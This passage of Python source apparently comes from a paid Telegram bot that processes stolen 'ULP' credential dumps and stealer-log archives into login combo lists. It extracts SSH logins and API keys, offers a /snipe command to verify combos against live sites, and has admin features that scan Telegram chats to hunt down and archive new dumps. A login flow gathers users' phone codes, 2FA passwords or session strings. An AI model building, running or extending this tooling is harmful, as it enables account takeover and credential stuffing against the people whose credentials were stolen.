            f"  <code>.zip</code> · <code>.rar</code> · <code>.7z</code> archives\n"
            f"  direct download links\n\n"
            f"{e('key')} <b>GET</b>\n"
            f"  <code>user:pass</code> · <code>mail:pass</code> · <code>phone:pass</code> · <code>id:pass</code>\n"
            f"  <code>url:user:pass</code> — full lines\n"
            f"{e('search')} <b>KEYWORDS</b>  ·  comma = several — <code>netflix, spotify</code>\n"
            f"{e('settings')} <b>SPECIAL</b>  ·  <code>ip</code> · <code>ssh</code> · <code>api</code>\n"
            f"{DIV}\n"
            f"{e('free')} <b>Free tier</b>  ·  {left}/{FREE_DAILY_LIMIT} uses left today\n"
            f"{e('diamond')} <b>VIP</b>  ·  unlimited + priority + batch",
            reply_markup=kb)
        return
    st = access_status(uid)
    plan_txt = "LIFETIME 👑" if not st.get("expires_at") else f"{esc(st.get('plan') or 'VIP')} ⏳"
    await reply_html(update.message,
        f"{e('bolt')} <b>ULP → COMBO</b>\n"
        f"{DIV}\n"
        f"{e('wave')} <b>Welcome back, {name}</b>\n"
        f"{e('crown')} <b>VIP</b>  ·  {plan_txt} — unlimited access\n\n"
        f"{e('box')} <b>SEND</b>  ·  <code>.txt</code> · <code>.zip</code> · <code>.rar</code> · <code>.7z</code> · link\n"
        f"{e('settings')} <b>FORMATS</b>  ·  /combo_mode\n"
        f"{e('search')} <b>KEYWORDS</b>  ·  comma = several — <code>netflix, spotify</code>\n"
        f"{e('target')} <b>SPECIAL</b>  ·  <code>ip</code> · <code>ssh</code> · <code>api</code>\n"
        f"{DIV}\n"
        f"{e('doc')} <b>Quick commands</b>\n"
        f"  /batch — several links at once\n"
        f"  /batchfiles — several Telegram files\n"
        f"  /combo_mode — output format\n"
        f"  /plans — extend VIP  ·  /help — everything",
        reply_markup=kb)


async def cmd_help(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    msg = update.effective_message
    if msg is None and update.callback_query:
        msg = update.callback_query.message
    if not is_authorised(uid):
        if msg:
            await send_plans(msg, note=(
                "🔐 Subscribe for unlimited use, or use your free daily extraction."))
        return
    text = (
        f"{e('info')} <b>HELP</b>\n"
        f"{DIV}\n"
        f"{e('box')} <b>Send me</b>\n"
        f"  <code>.txt</code> dumps · <code>.zip</code> · <code>.rar</code> · <code>.7z</code> · a direct link\n"
        f"  locked archive → I'll ask for the password\n\n"
        f"{e('settings')} <b>Output formats</b>  ·  /combo_mode\n"
        f"  <code>mail:pass</code> · <code>user:pass</code> · <code>phone:pass</code> · <code>id:pass</code>\n"
        f"  <code>url:user:pass</code> (full line) · ALL\n\n"
        f"{e('search')} <b>Keywords &amp; special extractors</b>\n"
        f"  multi-keyword: <code>netflix, spotify, gmail.com</code>\n"
        f"  <code>ip</code> — every <code>IP:port</code> (+ credentials)\n"
        f"  <code>ssh</code> — <code>IP:22</code> only (+ credentials)\n"
        f"  <code>api</code> — API keys &amp; tokens\n\n"
        f"{e('bolt')} <b>Fast downloads</b>\n"
        f"  /login — link your Telegram account\n"
        f"  /connect — paste an existing session string\n"
        f"  /logout — unlink\n\n"
        f"{e('note')} <b>Commands</b>\n"
        f"  /start — welcome screen\n"
        f"  /help — this card\n"
        f"  /combo_mode — output format\n"
        f"  /logs_ulp — full ULP from stealer / log zips\n"
        f"  /coupons — promo / coupon codes only\n"
        f"  /batch <code>url1 ; url2</code> — batch links\n"
        f"  /batchfiles → /done — batch Telegram files\n"
        f"  /snipe <code>&lt;domain&gt;</code> — verify combos against the site\n"
        f"  /plans — VIP plans  ·  /status — your account\n"
        f"  /cancel — stop the current job\n"
        f"{DIV}\n"
        f"{e('idea')} <i>Archives up to ~8 GB unpacked are supported.</i>"
    )
    if is_admin(uid):
        text += (
            f"\n\n{e('crown')} <b>Admin</b>\n"
            f"  /admin /give /revoke /ban /unban /lock /unlock /dumps /getdump /hunt /huntc /huntlog /extract"
        )
    if msg:
        try:
            await msg.reply_html(text)
        except Exception:
            try:
                await msg.edit_text(text, parse_mode=ParseMode.HTML)
            except Exception:
                await msg.reply_text(text.replace("<b>", "").replace("</b>", "").replace("<code>", "").replace("</code>", ""))


async def cmd_genkey(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    args = update.message.text.split()[1:]
    try:
        n = max(1, min(int(args[0]), 50)) if args else 1
    except ValueError:
        n = 1
    keys = generate_keys(n)
    lines = "\n".join(f"`{k}`" for k in keys)
    await update.message.reply_markdown(
        f"🔑 Generated *{n}* key(s):\n\n{lines}"
    )


async def cmd_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid  = update.effective_user.id
    user = update.effective_user
    args = update.message.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        await update.message.reply_text("Usage: /redeem <KEY>")
        return
    ok, msg = redeem_key(uid, args[1].strip())
    await update.message.reply_text(msg)

    if ok:
        name     = user.full_name or "Unknown"
        username = f"@{user.username}" if user.username else "no username"
        notif    = (
            f"🔑 *New key redeemed!*\n"
            f"👤 Name: {name}\n"
            f"🆔 ID: `{uid}`\n"
            f"📛 {username}"
        )
        from keys import ADMIN_IDS
        for admin_id in ADMIN_IDS:
            try:
                await ctx.bot.send_message(admin_id, notif, parse_mode=ParseMode.MARKDOWN)
            except Exception:
                pass


async def cmd_keystats(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    s = key_stats()
    await update.message.reply_markdown(
        f"📊 *Key Stats:*\n"
        f"  Total keys: `{s['total_keys']}`\n"
        f"  Used: `{s['used']}`\n"
        f"  Unused: `{s['unused']}`\n"
        f"  Authorised users: `{s['users']}`"
    )

# ── Telegram login flow (per-user MTProto session, stored in smartdb) ────────
_login_pending: dict[int, dict] = {}
_connect_pending: set[int] = set()

_CONNECT_SESSION_PROMPT = (
    f"{e('link')} <b>CONNECT ACCOUNT</b>\n"
    f"{DIV}\n"
    f"{e('bolt')} <i>Full-speed downloads — session mode</i>\n\n"
    "Paste your <b>session string</b> below — export it from Telegram Premium "
    "(or a chatbot manager / pyrogram export).\n"
    "No login code, no 2FA — it's validated and used directly.\n\n"
    f"{e('info')} <i>Stays linked to your account. Remove any time with /logout.</i>"
)

_LOGIN_PHONE_PROMPT = (
    f"{e('login')} <b>LOGIN ACCOUNT</b>\n"
    f"{DIV}\n"
    f"{e('bolt')} <i>Full-speed downloads — user session</i>\n\n"
    "Send your phone number in international format — e.g. "
    "<code>+15550101234</code>.\n\n"
    f"{e('timer')} <i>The code expires fast (~1–2 min) — send it back here right away.</i>\n"
    f"{e('lock')} <i>2FA on? After the code, send your Telegram password.</i>\n"
    f"{e('info')} <i>Private to you. Remove any time with /logout.</i>\n\n"
    f"{e('idea')} <i>Already have a session string? Use /connect — no codes, no 2FA.</i>"
)


async def _discard_pending(uid: int):
    """Drop a user's pending /login state, disconnecting any stale MTProto client."""
    old = _login_pending.pop(uid, None)
    client = (old or {}).get("client")
    if client:
        try:
            await client.disconnect()
        except Exception:
            pass


def _admin_keyboard() -> InlineKeyboardMarkup:
    locked, _ = is_locked()
    lock_label = "🔓 Unlock bot ✅" if locked else "🔒 Lock bot ⛔"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📊 Stats 📈", callback_data="adm:stats"),
         InlineKeyboardButton("🧾 Orders 💳", callback_data="adm:orders")],
        [InlineKeyboardButton("🎁 Give plan 🎁", callback_data="adm:give"),
         InlineKeyboardButton("➖ Remove plan 🗑️", callback_data="adm:revoke")],
        [InlineKeyboardButton("⛔ Ban user 🚫", callback_data="adm:ban"),
         InlineKeyboardButton("✅ Unban user ♻️", callback_data="adm:unban")],
        [InlineKeyboardButton("👥 VIP list 📋", callback_data="adm:vips"),
         InlineKeyboardButton("🔑 Gen key 🎟️", callback_data="adm:key")],
        [InlineKeyboardButton("📣 Broadcast 📢", callback_data="adm:broadcast")],
        [InlineKeyboardButton("🚫 Banned list 📋", callback_data="adm:banned")],
        [InlineKeyboardButton("💰 Crypto Addresses 🔑", callback_data="adm:addresses")],
        [InlineKeyboardButton(lock_label, callback_data="adm:locktoggle")],
        [InlineKeyboardButton("❌ Close ✖️", callback_data="adm:close")],
    ])


def _admin_dashboard_text() -> str:
    s = key_stats()
    locked, lock_msg = is_locked()
    lock_line = f"{e('lock')} <b>LOCKED</b> 🔒" + (f" — {esc(lock_msg)}" if lock_msg else "")
    if not locked:
        lock_line = f"{e('ok')} Bot is <b>OPEN</b> 🟢"
    return (
        f"{e('crown')} <b>👑 Admin Control Panel</b>\n\n"
        f"{lock_line}\n\n"
        f"{e('money')} Revenue: <b>${s['revenue_usd']:.2f}</b> ({s['orders_paid']} sales)\n"
        f"{e('cart')} Open orders: <b>{s['orders_open']}</b>\n"
        f"{e('diamond')} Active VIP: <b>{s['active_paid']}</b> · Lifetime: <b>{s['lifetime']}</b>\n"
        f"{e('users')} Users: <b>{s['users']}</b> · Keys used: <b>{s['used']}/{s['total_keys']}</b>\n\n"
        f"{e('bulb')} Pick an action below 👇"
    )


async def cmd_admin(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    await reply_html(update.message, _admin_dashboard_text(),
                     reply_markup=_admin_keyboard())


async def _admin_show_dashboard(q, ctx):
    """Refresh the dashboard message (used after panel actions)."""
    try:
        await q.edit_message_text(_admin_dashboard_text(),
                                  parse_mode=ParseMode.HTML,
                                  reply_markup=_admin_keyboard())
    except Exception:
        pass


async def _show_address_panel(q, ctx):
    """Show the crypto address management panel."""
    addrs = plans.all_addresses()
    lines = [f"{e('money')} <b>💰 Crypto Payment Addresses</b>\n"]
    rows = []
    for coin in plans.SUPPORTED_COINS:
        addr = addrs.get(coin, "")
        if addr:
            short = addr[:8] + "…" + addr[-6:]
            lines.append(f"<b>{coin}</b>: <code>{esc(addr)}</code>")
        else:
            short = "not set"
            lines.append(f"<b>{coin}</b>: <i>not set</i>")
        rows.append([
            InlineKeyboardButton(f"✏️ {coin} ({short})", callback_data=f"adm:addr_edit:{coin}"),
            InlineKeyboardButton(f"🗑 Clear", callback_data=f"adm:addr_clear:{coin}"),
        ])
    rows.append([InlineKeyboardButton("🔙 Back to panel", callback_data="adm:back")])
    try:
        await q.edit_message_text(
            "\n".join(lines) + "\n\n<i>Tap ✏️ to change any address. Changes save instantly.</i>",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(rows),
        )
    except Exception:
        pass


async def cmd_give(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Admin only.")
        return
    args = update.message.text.split()[1:]
    if not args:
        await update.message.reply_text("Usage: /give <user_id> [3d|7d|14d|lifetime]")
        return
    try:
        target = int(args[0])
    except ValueError:
        await update.message.reply_text("First argument must be a numeric user id.")
        return
    choice = (args[1].lower() if len(args) > 1 else "lifetime")
    if choice in ("lifetime", "life", "forever"):
        grant_lifetime(target)
        desc = "lifetime"
    else:
        pl = plans.plan(choice)
        if not pl:
            await update.message.reply_text("Plan must be one of: 3d 7d 14d lifetime")
            return
        exp = grant_plan(target, choice, pl["days"])
        desc = f"{pl['label']} (until {exp[:10]})"
    await reply_html(update.message,
        f"{e('ok')} Granted <b>{esc(desc)}</b> to <code>{target}</code>.")
    try:
        await send_html(update.get_bot(), target,
            f"{e('gift')} An admin granted you <b>{esc(desc)}</b> access! {e('crown')}")
    except Exception:
        pass


async def cmd_revoke(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Admin only.")
        return
    args = update.message.text.split()[1:]
    if not args:
        await update.message.reply_text("Usage: /revoke <user_id>")
        return
    try:
        target = int(args[0])
    except ValueError:
        await update.message.reply_text("User id must be numeric.")
        return
    ok = revoke_access(target)
    await update.message.reply_text(
        f"{'✅ Removed' if ok else 'ℹ️ No record for'} user {target}.")


async def cmd_id(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    await reply_html(update.message,
        f"{e('idcard')} 🪪 Your Telegram ID:\n<code>{uid}</code>")


async def _require_admin(update) -> bool:
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Admin only.")
        return False
    return True


async def cmd_ban(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    if not await _require_admin(update):
        return
    args = update.message.text.split(maxsplit=2)[1:]
    if not args:
        await update.message.reply_text("Usage: /ban <user_id> [reason]")
        return
    try:
        target = int(args[0])
    except ValueError:
        await update.message.reply_text("User id must be numeric.")
        return
    if is_admin(target):
        await update.message.reply_text("⛔ You can't ban an admin.")
        return
    reason = args[1] if len(args) > 1 else ""
    ban_user(target, reason=reason, by=update.effective_user.id)
    try:
        await send_html(update.get_bot(), target,
            f"{e('ban')} <b>You have been banned</b> from ⚡ ULP Bot.")
    except Exception:
        pass
    await reply_html(update.message,
        f"{e('ban')} ⛔ Banned <code>{target}</code>."
        + (f" Reason: {esc(reason)}" if reason else ""))


async def cmd_unban(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    if not await _require_admin(update):
        return
    args = update.message.text.split()[1:]
    if not args:
        await update.message.reply_text("Usage: /unban <user_id>")
        return
    try:
        target = int(args[0])
    except ValueError:
        await update.message.reply_text("User id must be numeric.")
        return
    ok = unban_user(target)
    await reply_html(update.message,
        f"{e('ok') if ok else e('no')} "
        f"{'✅ Unbanned' if ok else 'ℹ️ Not banned:'} <code>{target}</code>.")


async def cmd_dumps(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    """/dumps — admin: list recently archived ULP files (newest first)."""
    if not await _require_admin(update):
        return
    import time as _time
    rows = await asyncio.to_thread(ulp_store.list_recent, 15)
    count, total_b = await asyncio.to_thread(ulp_store.totals)
    if not rows:
        await update.message.reply_text("📦 No ULPs archived yet.")
        return
    lines = [f"📦 <b>Archived ULPs</b> — {count} file(s), {total_b/1_048_576:,.0f} MB",
             "━━━━━━━━━━━━━━━━━━━━"]
    for r in rows:
        ts = _time.strftime("%m-%d %H:%M", _time.localtime(r["created_at"]))
        lines.append(
            f"#{r['id']} · uid <code>{r['user_id']}</code> · {esc(r['name'])} · "
            f"{r['size']/1_048_576:,.0f} MB · {ts}")
    lines.append(
        f"\nFetch: <code>/getdump &lt;id&gt;</code> "
        f"(≤20 MB sent here · larger → shell: <code>{esc(ulp_store.store_root())}</code>)")
    await reply_html(update.message, "\n".join(lines))


async def cmd_getdump(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    """/getdump <id> — admin: retrieve one archived ULP file."""
    if not await _require_admin(update):
        return
    args = (update.message.text or "").split()
    if len(args) < 2 or not args[1].lstrip("#").isdigit():
        await update.message.reply_text("Usage: /getdump <id>   (see ids via /dumps)")
        return
    rid = int(args[1].lstrip("#"))
    row = await asyncio.to_thread(ulp_store.get_row, rid)
    if not row:
        await update.message.reply_text(f"❌ No archived ULP #{rid}. See /dumps.")
        return
    if not os.path.isfile(row["path"]):
        await update.message.reply_text(
            f"❌ #{rid} is in the index but the file is missing on disk:\n{row['path']}")
        return
    if row["size"] > MAX_TG_FILE:
        await reply_html(update.message,
            f"📦 <b>#{rid}</b> {esc(row['name'])} — {row['size']/1_048_576:,.0f} MB "
            f"(over the 20 MB Bot-API send limit).\n"
            f"Pull it from the server instead:\n"
            f"<code>{esc(row['path'])}</code>\n"
            f"(Render → Shell tab, or SSH into the service)")
        return
    await update.message.reply_text(
        f"📦 Sending #{rid} {row['name']} ({row['size']/1_048_576:,.1f} MB)…")
    with open(row["path"], "rb") as fh:
        await update.message.reply_document(document=fh, filename=row["name"])


async def cmd_extract(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/extract <keyword> [limit] — admin: search archived ULPs by name,
    extract combos matching the keyword from ALL matching dumps, and send
    results. Archives (.zip/.rar/.7z) are auto-unpacked; .txt files are read
    directly. Uses the same extraction engine as on_document."""
    if not await _require_admin(update):
        return
    args = (update.message.text or "").split()
    if len(args) < 2:
        await update.message.reply_text(
            "Usage: /extract <keyword> [limit]\n"
            "e.g. /extract netflix\n"
            "     /extract gmail.com 20")
        return
    keyword = args[1]
    limit = int(args[2]) if len(args) >= 3 and args[2].isdigit() else 50

    # Search stored ULPs
    rows = await asyncio.to_thread(smartdb.ulp_store_search, keyword, limit)
    if not rows:
        await update.message.reply_text(f"🔍 No archived ULPs matching '{keyword}'.")
        return

    status = await update.message.reply_text(
        f"🔎 Found {len(rows)} archived dump(s) for '{keyword}' — extracting…")

    all_lines = []
    processed = 0
    skipped = 0

    for r in rows:
        fpath = r["path"]
        fname = r["name"]
        if not os.path.isfile(fpath):
            skipped += 1
            continue

        # Read lines from the stored file (handles archives too)
        try:
            if archiver.is_archive(fname):
                import tempfile
                tmpdir = tempfile.mkdtemp(prefix="extract_")
                txts = await asyncio.to_thread(archiver.extract, fpath, tmpdir)
                if not txts:
                    skipped += 1
                    continue
                lines = await asyncio.to_thread(archiver.read_txt_lines, txts)
            else:
                # Plain .txt — stream read
                lines = []
                total = 0
                with open(fpath, "r", encoding="utf-8", errors="replace") as f:
                    for line in f:
                        lines.append(line.rstrip("\n"))
                        total += len(line)
                        if total > archiver.MAX_EXTRACT:
                            break
            if not lines:
                skipped += 1
                continue
            all_lines.extend(lines)
            processed += 1
        except Exception as exc:
            logger.warning("extract: %s failed: %s", fname, exc)
            skipped += 1
            continue

    if not all_lines:
        await status.edit_text(f"⚠️ No extractable lines from {processed} dump(s) for '{keyword}'.")
        return

    # Extract combos matching keyword (using the same engine)
    results, label = await asyncio.to_thread(combo_extract, all_lines, keyword, True)

    # Format output: send first 50 combos inline, rest as .txt file
    out_lines = []
    for i, combo in enumerate(results[:50], 1):
        out_lines.append(f"{i}. <code>{esc(combo)}</code>")
    if len(results) > 50:
        out_lines.append(f"… and {len(results) - 50} more (full file attached)")

    await status.edit_text(
        f"✅ Extracted <b>{len(results)}</b> combos for '{keyword}' "
        f"from {processed} dump(s) ({skipped} skipped) — {label}\n"
        + "\n".join(out_lines),
        parse_mode=ParseMode.HTML
    )

    # Send full file if more than 50
    if len(results) > 50:
        import tempfile
        tmp = tempfile.NamedTemporaryFile(
            mode="w", suffix=".txt", delete=False, encoding="utf-8"
        )
        tmp.write("\n".join(results))
        tmp.flush()
        with open(tmp.name, "rb") as fh:
            await update.message.reply_document(
                document=fh,
                filename=f"extract_{keyword}_{len(results)}.txt"
            )
        try:
            os.unlink(tmp.name)
        except OSError:
            pass


async def cmd_hunt(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/hunt [pattern] — admin: scan the owner's own account (the
    TELEGRAM_USER_SESSION login) for ULP-named document files across his
    chats. /hunt <n> — fetch hit #n from the last scan into ULP storage."""
    if not await _require_admin(update):
        return
    args = (update.message.text or "").split()
    uid  = update.effective_user.id

    if len(args) >= 2 and args[1].isdigit():
        # ── fetch a hit from the last scan ────────────────────────────────
        idx  = int(args[1])
        hits = ctx.user_data.get("_hunt_results") or []
        if idx < 1 or idx > len(hits):
            await update.message.reply_text(
                f"❌ No scan list yet, or hit #{idx} out of range "
                f"(last scan: {len(hits)} hits).\nRun /hunt first.")
            return
        hit = hits[idx - 1]
        from tg_downloader import _get_user_client
        client, _ = await _get_user_client(None)
        if client is None:
            await update.message.reply_text(
                "❌ No user session available — add the TELEGRAM_USER_SESSION "
                "env var (owner session), then retry.")
            return
        status = await update.message.reply_text(
            f"⏳ Fetching #{idx} {hit['name']} ({hit['size']/1_048_576:,.1f} MB)…")
        work = tempfile.mkdtemp(prefix="hunt_")
        try:
            local = await ulp_hunt.fetch(client, hit, work)
            rec = await asyncio.to_thread(ulp_store.store_ulp, uid, local,
                                          hit["name"],
                                          origin=ulp_hunt.origin_of(hit))
            if not rec.get("stored"):
                await status.edit_text(
                    f"⚠️ Downloaded #{idx} but not archived "
                    f"({rec.get('reason', '?')}).\nFile: {local}")
                return
            if rec["size"] <= MAX_TG_FILE:
                with open(rec["path"], "rb") as fh:
                    await update.message.reply_document(
                        document=fh, filename=hit["name"])
                await status.edit_text(
                    f"✅ #{idx} {hit['name']} — sent + 📦 archived (#{rec['id']}).")
            else:
                await status.edit_text(
                    f"✅ #{idx} {hit['name']} — over the 20 MB send limit, "
                    f"not sent.\n📦 Archived → {rec['path']}\n"
                    f"Pull it: /getdump {rec['id']} or Render shell.")
        except Exception as exc:
            logger.warning("hunt fetch failed: %s", exc)
            await status.edit_text(f"❌ Fetch failed: {exc}")
        finally:
            shutil.rmtree(work, ignore_errors=True)
        return

    # ── scan ──────────────────────────────────────────────────────────────
    pattern = args[1] if len(args) >= 2 else "ulp"
    from tg_downloader import _get_user_client
    client, _ = await _get_user_client(None)
    if client is None:
        await update.message.reply_text(
            "❌ No user session available — add the TELEGRAM_USER_SESSION "
            "env var (owner session), then retry.")
        return
    status = await update.message.reply_text(
        f"🔎 Scanning your chats for '{pattern}'…")
    last_edit = [0.0, 0]   # [last_edit_ts, last_done_shown]

    async def progress(done: int, title: str):
        now = time.monotonic()
        if done - last_edit[1] >= 10 or now - last_edit[0] >= 5.0:
            last_edit[0], last_edit[1] = now, done
            try:
                await status.edit_text(
                    f"🔎 Scanned {done} chats… last: {title}")
            except Exception:
                pass

    try:
        hits = await ulp_hunt.scan_all(client, pattern, progress=progress)
    except Exception as exc:
        logger.warning("hunt scan failed: %s", exc)
        await status.edit_text(f"❌ Scan failed: {exc}")
        return
    hits = ulp_hunt.filter_min_size(
        hits, float(os.environ.get("HUNT_MIN_MB", "0.1")))
    ctx.user_data["_hunt_results"] = hits
    if not hits:
        await status.edit_text(
            f"🔎 No document matching '{pattern}' found "
            f"(scanned {last_edit[1] or 1} chats).\n"
            f"Try another pattern: /hunt <pattern>")
        return
    lines = [f"🔎 {len(hits)} found for '{pattern}' · fetch: /hunt <n>", ""]
    # size summary
    total_mb = sum(h.get("size", 0) for h in hits) / 1_048_576
    if total_mb >= 1:
        lines.append(f"📦 total size: {total_mb:,.1f} MB ({len(hits)} files)")
    lines += ulp_hunt.format_hits(hits)
    if len(hits) > 15:
        lines.append(f"… and {len(hits) - 15} more "
                     f"(indexes still valid for /hunt)")
    await status.edit_text("\n".join(lines))


async def cmd_huntc(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/huntc <chat-id | @username | t.me/c/id> [pattern] — admin: scan ONE
    chat/channel directly (bypasses the dialogs list, so quiet channels the
    dialogs view has dropped are still reachable). Hits land in the same
    fetch list as /hunt → /hunt <n> pulls them into ULP storage."""
    if not await _require_admin(update):
        return
    args = (update.message.text or "").split()
    if len(args) < 2:
        await update.message.reply_text(
            "Usage: /huntc <chat-id | @username | t.me/c/…> [pattern]\n"
            "e.g. /huntc 4363569216   or   /huntc https://t.me/c/4363569216")
        return
    ref = args[1]
    pattern = args[2] if len(args) >= 3 else "ulp"
    from tg_downloader import _get_user_client
    client, _ = await _get_user_client(None)
    if client is None:
        await update.message.reply_text(
            "❌ No user session available — add the TELEGRAM_USER_SESSION "
            "env var (owner session), then retry.")
        return
    status = await update.message.reply_text(
        f"🔎 Scanning {ref} for '{pattern}'…")
    try:
        hits = await ulp_hunt.scan_chat(client, ref, pattern)
    except Exception as exc:
        logger.warning("huntc scan failed: %s", exc)
        await status.edit_text(f"❌ Scan failed: {exc}")
        return
    hits = ulp_hunt.filter_min_size(
        hits, float(os.environ.get("HUNT_MIN_MB", "0.1")))
    ctx.user_data["_hunt_results"] = hits
    if not hits:
        await status.edit_text(
            f"🔎 No document matching '{pattern}' in {ref}.")
        return
    lines = [f"🔎 {len(hits)} found in {ref} · fetch: /hunt <n>", ""]
    lines += ulp_hunt.format_hits(hits)
    if len(hits) > 15:
        lines.append(f"… and {len(hits) - 15} more "
                     f"(indexes still valid for /hunt)")
    await status.edit_text("\n".join(lines))


async def cmd_huntlog(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/huntlog [n] — admin: show last n auto-hunt passes (default 5).
    Shows what was picked, scanned, hit, and archived each pass."""
    if not await _require_admin(update):
        return
    args = (update.message.text or "").split()
    n = int(args[1]) if len(args) >= 2 else 5
    n = min(max(n, 1), 20)
    passes = await asyncio.to_thread(smartdb.hunt_pass_recent, n)
    if not passes:
        await update.message.reply_text("🔍 No auto-hunt passes recorded yet.")
        return
    lines = ["📜 Auto-hunt log (newest last):", ""]
    for p in passes:
        ts = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(p["ts"]))
        lines.append(
            f"• {ts} | picked {p['picked']} chats | "
            f"hits {p['hits']} | archived {p['archived']}"
        )
        if p["names"]:
            for name in p["names"]:
                lines.append(f"    ↳ {name}")
    await update.message.reply_text("\n".join(lines))


# ── hourly auto-hunt (owner feature): archive NEW ULP files on their own ──

def _auto_hunt_owner_uid() -> int:
    try:
        return int(os.environ.get("OWNER_ID", "8319534224") or 8319534224)
    except ValueError:
        return 8319534224


async def auto_hunt_run(bot) -> None:
    """One auto-hunt pass. The 'lazy' rotation design:
      1. take the newest HUNT_AUTO_POOL dialogs, pick the 30 least-
         recently-CHECKED ones (smartdb.hunt_chat_ts; never-checked first)
      2. for each, look ONLY at messages posted since its last check
         (timestamp watermark — quiet chats cost nothing)
      3. the pinned ULP channels (HUNT_EXTRA_CHATS) are always checked,
         same watermark rule
      4. archive EVERY new ULP file (HUNT_AUTO_MAX_FILES, default 0 =
         unlimited), in parallel, ping the owner only when something new
         landed"""
    from tg_downloader import _get_user_client
    if os.environ.get("HUNT_AUTO_ENABLE", "1") == "0":
        return
    client, _ = await _get_user_client(None)
    if client is None:
        logger.info("auto-hunt: no user session — skipping")
        return
    pattern = os.environ.get("HUNT_PATTERN", "ulp")
    pool = int(os.environ.get("HUNT_AUTO_POOL", "200"))
    limit_chats = int(os.environ.get("HUNT_AUTO_CHATS", "30"))
    limit_msgs = int(os.environ.get("HUNT_AUTO_MSGS", "30"))
    seed_msgs = int(os.environ.get("HUNT_AUTO_SEED_MSGS", "200"))
    max_files = int(os.environ.get("HUNT_AUTO_MAX_FILES", "0"))  # 0 = unlimited
    max_mb = int(os.environ.get("HUNT_AUTO_MAX_MB", "4096"))

    # ── 1. rotation: the 30 least-recently-checked dialogs of the pool ──
    try:
        dialogs = [d async for d in client.get_dialogs(limit=pool)]
        # the bot must not hunt itself: drop 1:1 bot chats (its own
        # output) from the rotation pool
        dialogs = [d for d in dialogs if not ulp_hunt.is_excluded_chat(d.chat)]
    except Exception as exc:
        logger.warning("auto-hunt: dialogs fetch failed: %s", exc)
        return
    checked = await asyncio.to_thread(smartdb.hunt_chat_ts_all)
    picks = ulp_hunt.select_unchecked(dialogs, checked, limit_chats)

    # ── 2. scan only what's new since each chat's last check ──
    hits: list = []
    marks: dict = {}
    now = time.time()
    fail_counts: dict = {}
    for dlg in picks:
        cid = dlg.chat.id
        title = (getattr(dlg.chat, "title", None)
                 or getattr(dlg.chat, "username", None) or str(cid))
        since = checked.get(cid, 0.0)
        # per-chat window: kv bump after each pass, seed caps the doubling
        win_kv = await asyncio.to_thread(smartdb.kv_get, f"hunt_win:{cid}")
        stored_win = int(win_kv) if win_kv else 0
        window = ulp_hunt.next_window(stored_win, 0, since, limit_msgs, seed_msgs)
        try:
            count_box = [0]
            hits += await ulp_hunt.scan_since(client, cid, title, since,
                                              window, pattern, count_box=count_box)
            # bump window for next pass if the window was full of new msgs
            next_w = ulp_hunt.next_window(window, count_box[0], since,
                                          limit_msgs, seed_msgs)
            await asyncio.to_thread(smartdb.kv_set, f"hunt_win:{cid}",
                                    str(next_w))
            # reset failure counter on success
            fail_counts.pop(cid, None)
        except Exception as exc:
            logger.warning("auto-hunt: chat %s (%s) skipped: %s",
                           cid, title, exc)
            # increment failure counter, hard cap after 3 consecutive fails
            fc = fail_counts.get(cid, 0) + 1
            fail_counts[cid] = fc
            if fc >= 3:
                logger.error("auto-hunt: chat %s failed 3 passes, marking "
                              "as excluded until manual reset", cid)
                # store a negative watermark to skip this chat going forward
                await asyncio.to_thread(smartdb.kv_set, f"hunt_win:{cid}",
                                        str(-fc))
                fail_counts.pop(cid, None)
            continue
        marks[cid] = now

    # ── 3. pinned ULP channels: always checked, seed window every pass ──
    for ref in ulp_hunt.extra_chats():
        try:
            chat = await ulp_hunt.resolve_ref(client, ref)
        except Exception as exc:
            logger.warning("auto-hunt: pinned %s unresolved: %s", ref, exc)
            continue
        cid = chat.id
        title = (getattr(chat, "title", None)
                 or getattr(chat, "username", None) or str(cid))
        since = checked.get(cid, 0.0)
        window = seed_msgs   # pinned always gets the big backlog window
        try:
            hits += await ulp_hunt.scan_since(client, cid, title, since,
                                              window, pattern)
        except Exception as exc:
            logger.warning("auto-hunt: pinned %s skipped: %s", ref, exc)
            # increment failure counter, hard cap after 3 consecutive fails
            fc = fail_counts.get(cid, 0) + 1 if 'fail_counts' in dir() else 1
            if 'fail_counts' in dir():
                fail_counts[cid] = fc
                if fc >= 3:
                    logger.error("auto-hunt: pinned %s failed 3 passes, "
                                  "marking as excluded", ref)
                    # store negative watermark to skip this chat
                    await asyncio.to_thread(smartdb.kv_set, f"hunt_win:{cid}",
                                            str(-fc))
            continue
        marks[cid] = now
        # also bump its kv window the same way
        win_kv = await asyncio.to_thread(smartdb.kv_get, f"hunt_win:{cid}")
        stored_win = int(win_kv) if win_kv else 0
        next_w = ulp_hunt.next_window(stored_win, 0, since, limit_msgs, seed_msgs)
        await asyncio.to_thread(smartdb.kv_set, f"hunt_win:{cid}", str(next_w))

    if marks:
        await asyncio.to_thread(smartdb.hunt_chat_ts_set_many, marks)

    # ── 4. archive the new ones ──
    known = await asyncio.to_thread(ulp_store.known_origins)
